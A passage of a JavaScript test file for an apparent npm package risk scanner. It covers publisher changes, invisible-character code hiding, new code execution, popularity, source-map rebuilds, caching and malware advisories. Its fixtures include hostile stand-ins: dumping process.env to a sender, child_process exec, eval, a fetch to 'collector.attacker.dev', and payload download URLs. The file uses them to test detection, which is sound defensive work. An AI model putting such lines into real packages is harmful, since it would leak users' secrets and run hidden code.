  assert.deepEqual(await told('1.0.1', '1.0.0'), [])
  await told('1.0.2', '1.0.0')
  const kept = cache.kept.get('risk/npm/versions circled@1.0.1')
  cache.kept.set('risk/npm/versions circled@1.0.1', { ...kept, manifest: { publisher: 'CircleCI' } })
  asked.length = 0
  assert.deepEqual(await told('1.0.2', '1.0.1'), [{ id: 'trusted-publisher-lost', severity: 'critical', was: 'CircleCI', now: 'someone' }])
  assert.deepEqual([asked[0], cache.kept.get('risk/npm/versions circled@1.0.1')], [`${REGISTRY}/circled`, kept])
})

test('invisible characters enough to hide code are told, red where new to a file: each byte written as one, not a stray few nor a list of emoji', async t => {
  const meta = { dependencies: {}, scripts: {} }
  // A byte each: VS1–VS16, then the supplement's.
  const hidden = Array.from({ length: 300 }, (_, at) => String.fromCodePoint(at % 2 === 0 ? 0xfe00 + at % 16 : 0xe0100 + at % 240)).join('')
  const payload = `const s = [\n${hidden.match(/.{1,60}/gsu).map(part => `  \`${part}\`,\n`).join('')}]\nrun(s)\n`
  const before = version('hides-code', '1.0.0', { 'package.json': '{}', 'index.js': 'run(1)\n', 'kept.js': payload }, meta, ago(60))
  const after = version('hides-code', '1.0.1', { 'package.json': '{}', 'index.js': payload, 'kept.js': payload, 'emoji.js': `x = '${'a\uFE0F'.repeat(45)}'\n`, 'stray.js': 'const a\u3164 = 1\n' }, meta, ago(40))
  npm(t, [{ name: 'hides-code', versions: [before, after] }])
  const { findings, files } = await assessNpm('hides-code', '1.0.1', { oldVersion: '1.0.0', now: NOW, downloads: false })
  assert.deepEqual(findings, [{ id: 'held-invisible', severity: 'critical', files: [{ path: 'index.js', found: 300, added: 300 }, { path: 'kept.js', found: 300 }] }])
  for (const path of ['index.js', 'emoji.js', 'stray.js']) assert.deepEqual(files[path].stamps, [{ name: 'Invisible', severity: 'high' }], `${path}: with any, stamped as the viewer tags it`)
  const alone = await assessNpm('hides-code', '1.0.0', { now: NOW, downloads: false })
  assert.deepEqual(alone.findings.map(({ id, severity }) => [id, severity]), [['held-invisible', 'high']], 'orange, with none to compare it with')
})

test('code new to a file is red where the package ran none of its kind, orange where another file did; what reads the environment, publishes or persists told apart, red either way', async t => {
  const meta = { dependencies: {}, scripts: {} }
  const env = 'send(JSON.stringify(process.env))\n', run = 'require("child_process").exec(cmd)\n'
  const of = (number, files, days) => version('grows', number, { 'package.json': '{}', ...files }, meta, ago(days))
  npm(t, [{ name: 'grows', versions: [of('1.0.0', { 'a.js': run + env }, 90), of('1.0.1', { 'a.js': run + env, 'b.js': run }, 80), of('1.0.2', { 'a.js': run + env, 'b.js': `${run}eval(x)\n` }, 70),
    of('1.0.3', { 'a.js': run + env, 'b.js': `${run}eval(x)\n${env}` }, 60)] }])
  const told = async (number, oldVersion) => Object.fromEntries((await assessNpm('grows', number, { oldVersion, now: NOW, downloads: false })).findings
    .map(({ id, severity, files }) => [id, [severity, ...files.filter(row => row.added).map(({ path, added }) => `${path}: ${Object.keys(added).join(', ')}`)]]))
  assert.deepEqual(await told('1.0.1', '1.0.0'), { 'held-runs-code': ['high', 'b.js: child-process'], 'held-whole-env': ['high'] }, 'a tool\'s next command, marked new all the same')
  assert.deepEqual(await told('1.0.2', '1.0.1'), { 'held-runs-code': ['critical', 'b.js: eval'], 'held-whole-env': ['high'] })
  assert.deepEqual(await told('1.0.3', '1.0.2'), { 'held-runs-code': ['high'], 'held-whole-env': ['critical', 'b.js: env'] })
})

test('a package npm counts no download of is as unpopular as can be, told so, but where its name is kept from OSV as private', async t => {
  npm(t, [{ name: 'newborn', versions: [version('newborn', '1.0.0', { 'package.json': '{}', 'index.js': 'eval(x)\n' }, { dependencies: {}, scripts: {} }, ago(1))] }])
  const assessed = async options => { const { findings, score } = await assessNpm('newborn', '1.0.0', { now: NOW, minimumReleaseAge: 0, ...options }); return [findings.at(-1), score.score] }
  assert.deepEqual(await assessed(), [{ id: 'popularity', severity: 'critical', tier: null, uncounted: true, level: 'is-unpopular' }, 28], 'raising what its eval calls for')
  for (const options of [{ osv: false }, { popularity: false }, { downloads: false }]) {
    const [last, score] = await assessed(options)
    assert.deepEqual([last.id, score], ['held-runs-code', 20])
  }
})

test('a package few download is flagged as unpopular, but where its popularity isn\'t asked, as own scopes take', async t => {
  const asked = npm(t, [{ name: 'own', versions: [version('own', '1.0.0', { 'package.json': '{}' }, { dependencies: {} }, ago(400))] }],
    { own: { start: '2026-08-01', end: '2026-10-11', downloads: [] } })
  assert.ok(ids(await assessNpm('own', '1.0.0', { now: NOW })).includes('popularity'))
  asked.length = 0
  assert.ok(!ids(await assessNpm('own', '1.0.0', { now: NOW, popularity: false })).includes('popularity'))
  assert.ok(!asked.some(url => url.startsWith('https://api.npmjs.org/downloads/')), 'nor its downloads asked')
})

test('a package few download is yellow at most where an account known to publish one of npm\'s most downloaded packages published the version', async t => {
  const by = account => ({ dependencies: {}, _npmUser: { name: account, email: 'a@example.com' } })
  const daily = perDay => ({ start: '2026-08-01', end: '2026-10-11', downloads: Array.from({ length: 72 }, (_, i) => ({ day: new Date(Date.parse('2026-08-01') + i * DAY).toISOString().slice(0, 10), downloads: perDay })) })
  npm(t, ['quiet', 'middling'].map(name => ({ name, versions: [version(name, '1.0.0', { 'package.json': '{}' }, by('stranger-account'), ago(400)),
    version(name, '1.1.0', { 'package.json': '{}' }, by(publishers[0]), ago(300))] })), { quiet: daily(0), middling: daily(500) })
  const popularity = async (name, number) => (await assessNpm(name, number, { now: NOW })).findings.find(({ id }) => id === 'popularity')
  assert.deepEqual(await popularity('quiet', '1.0.0'), { id: 'popularity', severity: 'critical', tier: null, level: 'is-unpopular' }, 'an unknown account\'s: red')
  assert.deepEqual(await popularity('quiet', '1.1.0'), { id: 'popularity', severity: 'moderate', tier: null, level: 'is-unpopular', known: true }, 'a known one\'s: yellow')
  assert.deepEqual([(await popularity('middling', '1.0.0')).severity, (await popularity('middling', '1.1.0')).severity], ['high', 'moderate'], 'orange, and yellow where known')
})

test('a package few download is yellow at most, failing a known account, in a known scope, one of npm\'s most downloaded packages\' or a known account\'s own, published with provenance, as a CI publishing names no account', async t => {
  const ci = { dependencies: {}, _npmUser: { name: 'GitHub Actions', email: 'npm-oidc-no-reply@github.com', trustedPublisher: { id: 'github', oidcConfigId: 'oidc:1' } } }
  // A version npm keeps a provenance statement for.
  const proven = published => { published.doc.dist.attestations = { provenance: { predicateType: 'https://slsa.dev/provenance/v1' } }; return published }
  const by = account => ({ dependencies: {}, _npmUser: { name: account, email: 'a@example.com' } })
  // A known account whose own scope is none of the most downloaded packages'.
  const owner = publishers.find(name => !knownScopes.includes(`@${name.toLowerCase()}`))
  const quiet = { start: '2026-08-01', end: '2026-10-11', downloads: [] }
  npm(t, [
    { name: '@babel/quiet-helper', versions: [proven(version('@babel/quiet-helper', '1.0.0', { 'package.json': '{}' }, ci, ago(400))),
      version('@babel/quiet-helper', '1.1.0', { 'package.json': '{}' }, by(publishers[0]), ago(300)), version('@babel/quiet-helper', '1.2.0', { 'package.json': '{}' }, ci, ago(200)),
      version('@babel/quiet-helper', '1.3.0', { 'package.json': '{}' }, by('stranger-account'), ago(100))] },
    { name: '@nobody-knows/quiet', versions: [proven(version('@nobody-knows/quiet', '1.0.0', { 'package.json': '{}' }, ci, ago(400)))] },
    { name: 'babel-quiet', versions: [proven(version('babel-quiet', '1.0.0', { 'package.json': '{}' }, ci, ago(400)))] },
    { name: `@${owner.toLowerCase()}/quiet`, versions: [proven(version(`@${owner.toLowerCase()}/quiet`, '1.0.0', { 'package.json': '{}' }, ci, ago(400)))] },
  ], { '@babel/quiet-helper': quiet, '@nobody-knows/quiet': quiet, 'babel-quiet': quiet, [`@${owner.toLowerCase()}/quiet`]: quiet })
  const popularity = async (name, number) => (await assessNpm(name, number, { now: NOW })).findings.find(({ id }) => id === 'popularity')
  assert.deepEqual(await popularity('@babel/quiet-helper', '1.0.0'), { id: 'popularity', severity: 'moderate', tier: null, level: 'is-unpopular', known: true, scope: '@babel' },
    'a CI\'s in @babel, with provenance: yellow, the scope named')
  assert.equal((await popularity('@babel/quiet-helper', '1.2.0')).severity, 'critical', 'a CI\'s in it without provenance: red, as a stolen token publishes')
  assert.equal((await popularity('@babel/quiet-helper', '1.3.0')).severity, 'critical', 'an unknown account\'s in it, without: red')
  assert.deepEqual(await popularity('@babel/quiet-helper', '1.1.0'), { id: 'popularity', severity: 'moderate', tier: null, level: 'is-unpopular', known: true },
    'a known account\'s, as before: the account told first')
  assert.deepEqual(await popularity(`@${owner.toLowerCase()}/quiet`, '1.0.0'),
    { id: 'popularity', severity: 'moderate', tier: null, level: 'is-unpopular', known: true, scope: `@${owner.toLowerCase()}`, account: owner }, 'a CI\'s in a known account\'s own scope, with provenance: yellow, the account named')
  assert.equal((await popularity('@nobody-knows/quiet', '1.0.0')).severity, 'critical', 'a scope of none of them: red')
  assert.equal((await popularity('babel-quiet', '1.0.0')).severity, 'critical', 'no scope: red')
})

test('a known scope eases no more than popularity: a version too new is, and a publisher change tells as it would outside it', async t => {
  const by = account => ({ dependencies: {}, _npmUser: { name: account, email: 'a@example.com' } })
  const handed = name => ({ name, versions: [version(name, '1.0.0', { 'package.json': '{}' }, by('alice-unknown'), ago(400)), version(name, '1.1.0', { 'package.json': '{}' }, by('mallory-unknown'), ago(0.5))] })
  npm(t, [handed('@babel/handed'), handed('handed')])
  const assessed = name => assessNpm(name, '1.1.0', { oldVersion: '1.0.0', now: NOW, downloads: false })
  const [scoped, plain] = [await assessed('@babel/handed'), await assessed('handed')]
  assert.ok(ids(scoped).includes('too-new'), 'too new in @babel, as it would be anywhere')
  assert.equal(plain.findings.find(({ id }) => id === 'publisher')?.severity, 'high', 'an unknown account taking it from another: orange')
  assert.deepEqual(scoped.findings.find(({ id }) => id === 'publisher'), plain.findings.find(({ id }) => id === 'publisher'), 'its publisher change as outside a known scope')
})

test('a host where packages keep their code and docs, named anew, calls for no look; a host under it, or a repository it serves files from, does', () => {
  const side = files => ({ kind: 'sourcemap', npm: { manifest: {} }, json: { version: 3, sources: Object.keys(files), sourcesContent: Object.values(files) } })
  const base = side({ 'index.js': 'module.exports = 1\n' })
  const other = side({ 'index.js': 'module.exports = 1\n', 'lib/links.js': 'warn("https://github.com/lit/lit/issues")\nwarn("https://lit.dev/msg/dev-mode")\nget("https://api.github.com/repos")\n'
    + 'get("https://github.com/someone/payloads/raw/main/x.js")\nget("https://github.com/someone/tool/releases/download/v1/tool.tgz")\n'
    + 'get("https://github.com/someone/latest/releases/latest/download/x.js")\nexec("git clone https://github.com/someone/cloned.git")\n'
    + 'get("https://github.com/someone/blobbed/blob/main/x.js?raw=true")\nget("https://github.com/someone/unheard/route/x")\n'
    + 'get("https://github.com:443/someone/ported/raw/main/x.js")\nget("https://github.com./someone/dotted/raw/x.js")\nget("https://github.com/x/../someone/climbed/raw/x.js")\n'
    + 'see("https://github.com/lit/lit/issues/1434")\nsee("https://github.com/google/safe-html-types/blob/master/doc/safehtml-types.md")\n'
    + 'see("See https://github.com/webcomponents/polyfills/tree/master/packages/shadycss#usage.")\nsee("https://github.com/ExodusOSS/bytes/blob/main/README.md")\n'
    + 'get("https://github.com/someone/patched/pull/1.patch")\nget("https://github.com/someone/diffed/commit/abc123.diff")\nsee("https://github.com/lit/lit/blob/main/fix.patch")\n'
    + 'get("https://github.com/someone/encoded/blob/main/x.js?raw=%31")\nget("https://github.com/someone/escaped/pull/1%2Epatch")\n'
    + 'const flagged = /https:\\/\\/github\\.com\\/someone\\/flagged\\/pull\\/1\\.patch/i\n'
    + 'get("https://github.com/someone/built/actions/runs/1/artifacts/2")\nget("https://github.com/SomeOne/Patched/pull/2.patch")\n'
    + 'exec("git clone https://github.com/someone/suffixless")\nget("https://en.wikipedia.org/w/index.php?title=User:someone/x.js&action=raw")\n'
    + 'see("https://github.com/lit/lit/blob/main/README.md#use")\nsee("https://github.com/lit/lit/releases/tag/v2.0.0")\nsee("https://github.com/sponsors/someone")\n' })
  const hosts = npmCompareFindings(base, other, { added: [], changed: [] }).find(({ id }) => id === 'new-hosts')?.hosts.map(({ host }) => host)
  assert.deepEqual(hosts, ['api.github.com', 'github.com/someone/payloads', 'github.com/someone/tool', 'github.com/someone/latest', 'github.com/someone/cloned',
    'github.com/someone/blobbed', 'github.com/someone/unheard', 'github.com/someone/ported', 'github.com/someone/dotted', 'github.com/someone/climbed',
    'github.com/someone/patched', 'github.com/someone/diffed', 'github.com/someone/encoded', 'github.com/someone/escaped', 'github.com/someone/flagged', 'github.com/someone/built', 'github.com/someone/suffixless',
    'en.wikipedia.org'],
    'github.com\'s pages and lit.dev allowed; api.github.com, a host under one, named, and every repository github.com serves what it holds from, by any path but a page')
})

test('a new dependency on the caller\'s own package is told no tier nor age, nor is npm asked of it', async t => {
  const before = version('app', '1.0.0', { 'package.json': '{}', 'index.js': '' }, { dependencies: {} }, ago(30))
  const after = version('app', '1.0.1', { 'package.json': '{}', 'index.js': 'require("@mine/fresh")\nrequire("stranger")\n' },
    { dependencies: { '@mine/fresh': '^1.0.0', stranger: '^1.0.0' } }, ago(20))
  const asked = npm(t, [{ name: 'app', versions: [before, after] }, { name: 'stranger', versions: [version('stranger', '1.0.0', { 'package.json': '{}' }, {}, ago(21))] }])
  const added = async options => Object.fromEntries((await assessNpm('app', '1.0.1', { oldVersion: '1.0.0', now: NOW, ...options })).dependencies.added.map(row => [row.name, row]))
  asked.length = 0
  assert.equal((await added({})).stranger.level, 'is-unpopular', 'npm counts none of its downloads')
  assert.ok(asked.some(url => url.includes('mine')), 'and is asked of @mine/fresh, as of any other')
  asked.length = 0
  const own = await added({ owned: name => Promise.resolve(name.startsWith('@mine/')) })
  assert.deepEqual([own['@mine/fresh'].level, own['@mine/fresh'].created, own.stranger.level], [undefined, undefined, 'is-unpopular'], 'the caller\'s own told nothing of, another as before')
  assert.ok(!asked.some(url => url.includes('mine')), 'nor its downloads nor its first publish asked')
})

test('whether each new dependency is the caller\'s own is asked four at a time, and no more once a hundred others are told', async t => {
  const scopes = Array.from({ length: 150 }, (_, i) => `@s${i}/p`)
  const before = version('wide', '1.0.0', { 'package.json': '{}' }, { dependencies: {} }, ago(30))
  const after = version('wide', '1.0.1', { 'package.json': '{}' }, { dependencies: Object.fromEntries(scopes.map(name => [name, '^1.0.0'])) }, ago(20))
  const asked = npm(t, [{ name: 'wide', versions: [before, after] }])
  let calls = 0, most = 0, running = 0
  const owned = () => {
    calls++
    most = Math.max(most, ++running)
    return new Promise(resolve => { setImmediate(() => { running--; resolve(false) }) })
  }
  await assessNpm('wide', '1.0.1', { oldVersion: '1.0.0', now: NOW, owned })
  assert.ok(most <= 4, `${most} asked at once`)
  assert.ok(calls <= 103, `${calls} asked of 150, past the hundred told`)
  assert.equal(asked.filter(url => url.startsWith('https://api.npmjs.org/downloads/range/') && /s\d+(?:%2F|\/)p$/iu.test(url)).length, 100, 'a hundred told, as before')
})

test('a file become unreadable calls for less where its source map was rebuilt with it, or in a major release, as a publisher changed does', () => {
  const side = (at, files, manifest = {}) => ({ kind: 'sourcemap', npm: { name: 'built', version: at, manifest },
    json: { version: 3, sources: Object.keys(files), sourcesContent: Object.values(files) } })
  const short = 'a\n'.repeat(10)
  const long = name => `${'x'.repeat(3000)}\n//# sourceMappingURL=${name}.map\n`
  const found = (base, other) => Object.fromEntries(npmCompareFindings(base, other, { added: [], changed: [] })
    .filter(({ id }) => id === 'now-unreadable' || id === 'publisher').map(({ id, ...finding }) => [id, finding]))
  const map = mappings => JSON.stringify({ version: 3, mappings })
  const edited = found(side('1.0.0', { 'a.js': short, 'a.js.map': map('A') }), side('1.0.1', { 'a.js': long('a.js'), 'a.js.map': map('A') }))
  assert.equal(edited['now-unreadable'].severity, 'critical', 'its map as it was')
  const rebuilt = found(side('1.0.0', { 'a.js': short, 'a.js.map': map('A') }), side('1.0.1', { 'a.js': long('a.js'), 'a.js.map': map('B') }))
  assert.equal(rebuilt['now-unreadable'].severity, 'high')
  assert.deepEqual(rebuilt['now-unreadable'].files.map(row => row.rebuilt), [true])
  assert.equal(found(side('1.0.0', { 'a.css': short, 'a.css.map': map('A') }), side('1.0.1', { 'a.css': `${'x'.repeat(3000)}\n/*# sourceMappingURL=a.css.map */\n`, 'a.css.map': map('B') }))['now-unreadable']?.severity,
    'high', 'its map named in a block comment')
  const indexed = sections => JSON.stringify({ version: 3, sections: [{ offset: { line: 0, column: 0 }, map: JSON.parse(map(sections)) }] })
  assert.equal(found(side('1.0.0', { 'a.js': short, 'a.js.map': indexed('A') }), side('1.0.1', { 'a.js': long('a.js'), 'a.js.map': indexed('B') }))['now-unreadable'].severity,
    'high', 'an indexed map rebuilt')
  assert.equal(found(side('1.0.0', { 'a.js': short, 'a.js.map': indexed('A') }), side('1.0.1', { 'a.js': long('a.js'), 'a.js.map': '{"version":3,"sections":[null]}' }))['now-unreadable'].severity,
    'critical', 'an indexed map whose sections are none')
  const elsewhere = found(side('1.0.0', { 'lib/a.js': short, 'lib/a.js.map': map('A'), 'maps/a.map': map('A') }),
    side('1.0.1', { 'lib/a.js': `${'x'.repeat(3000)}\n//# sourceMappingURL=../maps/a.map\n`, 'lib/a.js.map': map('B'), 'maps/a.map': map('A') }))
  assert.equal(elsewhere['now-unreadable'].severity, 'critical', 'the map it names as it was, whatever map beside it changed')
  const named = found(side('1.0.0', { 'lib/a.js': short, 'maps/a.map': map('A') }),
    side('1.0.1', { 'lib/a.js': `${'x'.repeat(3000)}\n//# sourceMappingURL=../maps/a.map\n`, 'maps/a.map': map('B') }))
  assert.equal(named['now-unreadable'].severity, 'high', 'the map it names, by a path from its own, rebuilt')
  const inline = found(side('1.0.0', { 'a.js': short, 'a.js.map': map('A') }),
    side('1.0.1', { 'a.js': `${'x'.repeat(3000)}\n//# sourceMappingURL=data:application/json;base64,e30=\n`, 'a.js.map': map('B') }))
  assert.equal(inline['now-unreadable'].severity, 'critical', 'a map inline is no map rebuilt beside it')
  for (const name of ['/a.js.map', '//cdn.example/a.js.map', '\\\\cdn.example/a.js.map', '/package/lib/a.js.map', 'https://package.invalid/package/lib/a.js.map', 'https://one.invalid/one/lib/a.js.map', '//two.invalid/two/lib/a.js.map', '/one/lib/a.js.map', 'cdn.example%2Fa.js.map', 'a.js.map*elsewhere', 'a.js.map#x']) {
    const rooted = found(side('1.0.0', { 'lib/a.js': short, 'lib/a.js.map': map('A'), 'lib/cdn.example/a.js.map': map('A') }),
      side('1.0.1', { 'lib/a.js': `${'x'.repeat(3000)}\n//# sourceMappingURL=${name}\n`, 'lib/a.js.map': map('B'), 'lib/cdn.example/a.js.map': map('B') }))
    assert.equal(rooted['now-unreadable'].severity, 'critical', `${name}: a map from a site's root or another host is none beside it`)
  }
  for (const [path, name] of [['a.js', '../a.js.map'], ['lib/a.js', '../../a.js.map'], ['lib/a.js', '%2e%2e/%2E%2e/a.js.map']]) {
    const above = found(side('1.0.0', { [path]: short, 'a.js.map': map('A') }),
      side('1.0.1', { [path]: `${'x'.repeat(3000)}\n//# sourceMappingURL=${name}\n`, 'a.js.map': map('B') }))
    assert.equal(above['now-unreadable'].severity, 'critical', `${path} naming ${name}: a map above the package is none of its own`)
  }
  const encoded = found(side('1.0.0', { 'lib/a.js': short, 'a.js.map': map('A'), 'lib/%2e%2e/a.js.map': map('A') }),
    side('1.0.1', { 'lib/a.js': `${'x'.repeat(3000)}\n//# sourceMappingURL=%2e%2e/a.js.map\n`, 'a.js.map': map('A'), 'lib/%2e%2e/a.js.map': map('B') }))
  assert.equal(encoded['now-unreadable'].severity, 'critical', 'the map an encoded `..` names, as a browser resolves it, as it was')
  const text = 'module.exports = function long() { return 42 }\n'.repeat(40)
  const grown = `${text}${'x'.repeat(3000)}\n//# sourceMappingURL=a.js.map\n`
  const renamed = (was, now) => found(side('1.0.0', { 'src/a.js': text, ...was }), side('1.0.1', { 'dist/a.js': grown, ...now }))['now-unreadable'].severity
  assert.deepEqual([renamed({ 'dist/a.js.map': map('A') }, { 'dist/a.js.map': map('A') }), renamed({ 'src/a.js.map': map('A') }, { 'dist/a.js.map': map('A') }),
    renamed({ 'src/a.js.map': map('A') }, { 'dist/a.js.map': map('B') })], ['critical', 'critical', 'high'], 'renamed: the map where it lands as it was, or moved with it as it was; rebuilt')
  const manifest = found(side('1.0.0', { 'a.js': short, 'package.json': '{"version":"1.0.0"}' }),
    side('1.0.1', { 'a.js': `${'x'.repeat(3000)}\n//# sourceMappingURL=package.json\n`, 'package.json': '{"version":"1.0.1"}' }))
  assert.equal(manifest['now-unreadable'].severity, 'critical', 'a file it names that is no source map, changed as it may be')
  const fake = found(side('1.0.0', { 'a.js': short, 'a.js.map': 'x' }), side('1.0.1', { 'a.js': long('a.js'), 'a.js.map': 'y' }))
  assert.equal(fake['now-unreadable'].severity, 'critical', 'a .map that is no source map')
  const mixed = found(side('1.0.0', { 'a.js': short, 'a.js.map': map('A'), 'b.js': short }), side('1.0.1', { 'a.js': long('a.js'), 'a.js.map': map('B'), 'b.js': long('b.js') }))
  assert.equal(mixed['now-unreadable'].severity, 'critical', 'one file of them unexplained')
  const major = found(side('1.4.1', { 'a.js': short }, { publisher: 'known', knownAccounts: ['known'] }), side('2.0.0', { 'a.js': long('a.js') }, { publisher: 'new' }))
  assert.deepEqual([major['now-unreadable'].severity, major['now-unreadable'].major, major.publisher.severity, major.publisher.major], ['high', true, 'high', true])
  assert.equal(found(side('0.1.5', { 'a.js': short }), side('0.2.0', { 'a.js': long('a.js') }))['now-unreadable'].severity, 'high', '0.x: its minor is its major')
  assert.equal(found(side('1.4.1', { 'a.js': short }), side('1.5.0', { 'a.js': long('a.js') }))['now-unreadable'].severity, 'critical', 'a minor release')
})

test('what is read is kept by type, and an assessment kept needs no tarball', async t => {
  const files = { 'package.json': '{}', 'index.js': 'eval(x)\n' }
  const asked = npm(t, [{ name: 'kept', versions: [version('kept', '1.0.0', files, { dependencies: {} }, ago(400)), version('kept', '1.1.0', { ...files, 'more.js': 'fetch("https://collector.attacker.dev/x")' }, { dependencies: {} }, ago(300))] }],
    { kept: { start: '2026-08-01', end: '2026-10-11', days: Array.from({ length: 72 }, () => 10) } })
  const cache = store()
  const first = await assessNpm('kept', '1.1.0', { oldVersion: '1.0.0', now: NOW, cache })
  assert.deepEqual(ids(first), ['held-install-scripts', 'held-runs-code', 'new-hosts', 'popularity'], 'its install script and the eval it holds, kept from 1.0.0; a host named anew; few downloads')
  assert.deepEqual(first.findings.at(-1), { id: 'popularity', severity: 'critical', tier: null, level: 'is-unpopular' })
  assert.deepEqual([...cache.written].toSorted(), ['npm/tarballs', 'risk/npm/advisories', 'risk/npm/assessments', 'risk/npm/downloads', 'risk/npm/packages', 'risk/npm/summaries', 'risk/npm/versions'])
  asked.length = 0
  assert.deepEqual(await assessNpm('kept', '1.1.0', { oldVersion: '1.0.0', now: NOW, cache }), first)
  assert.deepEqual(asked, [], 'everything kept: npm isn\'t asked')
  const read = []
  const scan = () => assessNpm('kept', '1.1.0', { oldVersion: '1.0.0', now: NOW, cache: { ...cache, read: (type, key) => { read.push(type); return cache.read(type, key) } }, files: false })
  assert.deepEqual(await scan(), { ...first, files: {} })
  assert.ok(read.includes('risk/npm/summaries') && !read.includes('risk/npm/assessments'), 'without its files, its summary alone read')
  for (const key of cache.kept.keys()) if (key.startsWith('risk/npm/summaries ')) cache.kept.delete(key)
  read.length = 0
  assert.deepEqual(await scan(), { ...first, files: {} })
  assert.ok(read.includes('risk/npm/assessments') && [...cache.kept.keys()].some(key => key.startsWith('risk/npm/summaries ')), 'one kept before summaries were read whole, its summary kept')
  asked.length = 0
  await assessNpm('kept', '1.1.0', { oldVersion: '1.0.0', now: NOW + DAY, cache })
  assert.deepEqual(asked.toSorted(), [`${REGISTRY}/kept`, ADVISORIES, `${REGISTRY}/kept/latest`, OSV].toSorted(),
    'a day on, its deprecations and advisories asked again, as they are after an hour, its downloads kept a week; no tarball')
  asked.length = 0
  await assessNpm('kept', '1.1.0', { oldVersion: '1.0.0', now: NOW + 8 * DAY, cache })
  assert.ok(asked.some(url => /^https:\/\/api\.npmjs\.org\/downloads\/range\/[^/]+\/kept$/u.test(url)), 'a week on, its downloads asked again')
})

test('a version\'s advisories, its tarball and its downloads asked at once, once its facts are read; a failure told as the first of them failing would be', async t => {
  const days = Array.from({ length: 72 }, () => 10)
  const open = version('together', '1.0.0', { 'package.json': '{}' }, { dependencies: {} }, ago(30))
  const failing = version('failing', '1.0.0', { 'package.json': '{}' }, { dependencies: {} }, ago(30))
  npm(t, [{ name: 'together', versions: [open] }, { name: 'failing', versions: [failing] }], { together: { start: '2026-08-01', end: '2026-10-11', days } }, {},
    { 'failing@1.0.0': 503 })
  const answered = globalThis.fetch
  // npm's advisories answered once the tarball and the downloads are asked
  // too, or a moment on, so that one asked after them doesn't hang.
  const order = []
  let release = () => {}
  const gate = new Promise(resolve => { release = resolve; setTimeout(resolve, 500) })
  t.mock.method(globalThis, 'fetch', async (input, init) => {
    const url = String(input)
    const kind = url === ADVISORIES ? 'advisories' : url === open.doc.dist.tarball || url === failing.doc.dist.tarball ? 'tarball'
      : url.startsWith('https://api.npmjs.org/downloads/range/') ? 'downloads' : null
    if (kind) order.push(`${kind} asked`)
    if (order.includes('tarball asked') && order.includes('downloads asked')) release()
    if (kind === 'advisories') { await gate; order.push('advisories answered') }
    // Its downloads busy at once, before its advisories fail.
    if (kind === 'downloads' && url.endsWith('/failing')) return Response.json({}, { status: 429 })
    return answered(input, init)
  })
  await assessNpm('together', '1.0.0', { now: NOW, cache: store() })
  const answer = order.indexOf('advisories answered')
  assert.ok(order.indexOf('tarball asked') < answer && order.indexOf('downloads asked') < answer, `all three asked before its advisories were answered: ${order.join(', ')}`)
  await assert.rejects(assessNpm('failing', '1.0.0', { now: NOW, cache: store() }), error => error instanceof NpmRiskError && error.code === 'upstream-unavailable'
    && /advisories of failing@1\.0\.0/u.test(error.message), 'its advisories\' failure, though its downloads failed first')
})

test('a package\'s record and its versions\' read of the cache in one read where it reads records of any types at once', async t => {
  npm(t, [{ name: 'batched', versions: [version('batched', '1.0.0', { 'package.json': '{}' }, { dependencies: {} }, ago(400)), version('batched', '1.1.0', { 'package.json': '{}' }, { dependencies: {} }, ago(300))] }])
  const cache = store(), each = [], single = []
  const counted = { ...cache, read: (type, key) => { single.push(type); return cache.read(type, key) },
    readEach: entries => { each.push(entries.map(([type, key]) => `${type} ${key}`)); return Promise.all(entries.map(([type, key]) => cache.read(type, key))) } }
  const first = await assessNpm('batched', '1.1.0', { oldVersion: '1.0.0', now: NOW, downloads: false, cache: counted })
  each.length = 0
  single.length = 0
  assert.deepEqual(await assessNpm('batched', '1.1.0', { oldVersion: '1.0.0', now: NOW, downloads: false, cache: counted }), first)
  assert.deepEqual(each, [['risk/npm/packages batched', 'risk/npm/versions batched@1.1.0', 'risk/npm/versions batched@1.0.0']], 'its record and both versions\' at once')
  assert.ok(!single.includes('risk/npm/packages') && !single.includes('risk/npm/versions'), 'none of them read one by one')
  each.length = 0
  await assessNpm('batched', '1.1.0', { oldVersion: '1.0.0', now: NOW, downloads: false, cache: store() })
  assert.deepEqual(each, [], 'a cache reading one at a time read so')
})

test('an advisory is of malware where GitHub files it as embedded malicious code, or its title says so', () => {
  assert.equal(npmMalwareAdvisory({ cwe: ['CWE-506'], title: 'Critical severity vulnerability that affects event-stream and flatmap-stream' }), true)
  assert.equal(npmMalwareAdvisory({ cwe: ['CWE-94', 'CWE-506'], title: 'Embedded Malicious Code in node-ipc' }), true)
  assert.equal(npmMalwareAdvisory({ cwe: [], title: 'Malware in chalk' }), true)
  assert.equal(npmMalwareAdvisory({ id: 'MAL-2025-41443', cwe: [], title: 'Malicious code in nx (npm)' }), true, 'OSV\'s of a malicious package')
  assert.equal(npmMalwareAdvisory({ id: 'GHSA-kkkk-mmmm-nnnn', aliases: ['CVE-2025-1', 'MAL-2025-00005'], cwe: ['CWE-200'], title: 'Exposure of secrets' }), true, 'one OSV\'s of a malicious package names')
  assert.equal(npmMalwareAdvisory({ cwe: ['CWE-200'], title: 'Modified package published to npm, containing malware that exfiltrates private key material' }), true,
    '@solana/web3.js\'s GHSA-jcxm-7wvp-g6p5, its CWE not')
  assert.equal(npmMalwareAdvisory({ cwe: ['CWE-601'], title: 'Open redirect to a malicious URL' }), false, 'not every malicious thing is malware')
  assert.equal(npmMalwareAdvisory({ cwe: ['CWE-1321'], title: 'Prototype Pollution in lodash' }), false)
})

// An advisory as npm's registry answers `npm audit`, of malware unless its
// `cwe` says otherwise.
const advisory = (id, ghsa, title, range, cwe = ['CWE-506']) => ({ id, url: `https://github.com/advisories/${ghsa}`, title, severity: 'critical',
  vulnerable_versions: range, cwe, cvss: { score: 0, vectorString: null } })

test('malware first: a package npm took down, whatever version is asked, and an advisory of malware naming it; one npm removed told of by it alone', async t => {
  const holder = { description: 'security holding package', repository: { type: 'git', url: 'git+https://github.com/npm/security-holder.git' }, _npmUser: { name: 'npm', email: 'npm@npmjs.com' } }
  const left = version('taken', '1.0.0', { 'package.json': '{}' }, { dependencies: {} }, ago(400))
  const placeholder = version('taken', '0.0.1-security', { 'package.json': '{}', 'README.md': '# Security holding package' }, { dependencies: {}, ...holder }, ago(300))
  const kept = version('kept', '2.0.0', { 'package.json': '{}' }, { dependencies: {}, deprecated: 'use kept 3' }, ago(30))
  const posing = version('posing', '0.0.1-security', { 'package.json': '{}' }, { dependencies: {}, ...holder, _npmUser: { name: 'someone', email: 's@example.com' } }, ago(300))
  const asked = npm(t, [{ name: 'taken', versions: [left, placeholder], latest: '0.0.1-security' }, { name: 'kept', versions: [kept], removed: { '2.0.1': ago(20), '2.0.2': ago(10) } },
    { name: 'posing', versions: [posing] }], {}, {
